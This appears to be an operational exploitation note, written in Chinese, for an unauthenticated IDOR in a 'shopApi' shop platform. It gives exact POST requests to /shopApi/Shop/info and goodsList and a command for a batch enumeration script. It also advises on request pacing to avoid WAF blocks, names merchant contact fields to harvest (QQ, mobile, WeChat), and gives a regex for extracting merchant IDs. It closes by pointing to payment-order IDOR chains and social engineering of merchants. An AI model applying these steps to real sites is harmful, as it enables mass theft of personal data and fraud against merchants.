# shopApi /shopApi/Shop/info 数字 token 未授权遍历

## 定性
本节是 #547（同族 shopApi，`token`=公开 slug、`pageSize` 口径）的**部署变体**：该实例把 `token` 做成了
`/shop/<纯数字>` 的路径段，数字空间可爆破，因此不需要先拿到任何已知店铺 slug 就能横向铺开——
#547 里"token 不能填数字 id"的判据在这里反过来成立。

- 身份 = 请求体 `token`，服务端不校验登录态、不下发也不要求 Cookie。
- 一次请求即返回完整商户档案；`data.js[]` 里的插件 URL 带 `uid=` / `merchant_id=`，是商户主键。
- 同一 token 可直接调 `/shopApi/Shop/goodsList` 拉全量 `goods_key`（见下）。

## 前置
- 能访问目标，无需账号 / Cookie / CSRF / 特殊 UA。
- 接口只收 `POST` + `Content-Type: application/json`。
- 走代理时 curl 显式 `-x` 或 `--noproxy '*'`，否则回的是代理错误页。

## 1. 单点读档
```
POST /shopApi/Shop/info HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{"token":"688"}
```
判据（全满足才算成立）：
- `HTTP/1.1 200`、`Content-Type: application/json`
- `code=1`，`data.link` = `https://<TARGET>/shop/688`
- `data.nickname` / `data.goods_count` 有值
- 换成另一 token 立即是另一份档案；换成不存在的号（如 `1`、`3000`）→ `code:0`「店铺链接不存在」

响应敏感面：`nickname`、`contact_qq`、`contact_mobile`、`contact_wechat`（常三者同值）、
`login_province`、`create_time`、`goods_count` + 四个类型计数、`auth_status`、`deposit_money`。
`data.js[]` 形如
`/plugin/DualAuthBadge/api/badgeJs?uid=392...`、`/plugin/MallBeautification/Api/snow.html?merchant_id=392`
—— 用正则 `(?:uid|merchant_id)=(\d+)` 提取即得商户主键。

## 2. 批量枚举
`enum_shopinfo.py`（与本文件同目录）：
```bash
python3 enum_shopinfo.py https://<TARGET> 600 3000 0.15 out.jsonl 'http://<proxy>:<port>'
# 直连：最后一个参数省略
```
- 数字 token **不连续**：1~40 实测全空，命中集中在 600 以上（本目标 1–3000 仅 45 个有效），
  不要从 1 起线性死磕，可按 660/880/1400/1700/2600 这类已见簇做邻域扩扫（±30）。
- 0.15s 间隔、3000 号无封禁记录；目标有 WAF 时降到 0.4s。

## 3. 下一跳：拉全量商品 key
```
POST /shopApi/Shop/goodsList HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{"token":"688","page":1,"limit":20,"goods_type":"card"}
```
判据：200 + `code=1` + `data.total`、`data.list[].goods_key`。
`goods_type` 取值来自 info 的 `goods_type_sort`（card/article/resource/equity），逐个试。
拿到 `goods_key` 后可接订单/支付类未授权面（见 #549 的 Pay/order → Order/info 链）。

## 失败排查
| 现象 | 原因 |
|---|---|
| 405 | 用了 GET，`Shop/info` 只收 POST |
| 400 / JSON 解析错 | 缺 `Content-Type: application/json` 或 body 非合法 JSON |
| 400 且 body 正确 | `token` 传成了整数，改字符串 `{"token":"688"}` |
| `code:0 店铺链接不存在` | token 本身无效（区间空档 / 店铺已删），不是鉴权问题 |
| 全区间 0 命中 | 打到别的 shopApi 部署了：该站 token 可能仍是 slug，先打开 /shop/<x> 看路径段形态 |
| 返代理 HTML | 没带 `-x`（或本机代理必须 `--noproxy '*'`） |

## 影响边界
未登录可枚举全站商户身份 + 商品目录；不能直接写数据。价值在横向：商户主键可用于订单类 IDOR、
支付通道枚举与商户侧社工；`auth_status=0` 的店多为未认证小商户，经营数据价值较低。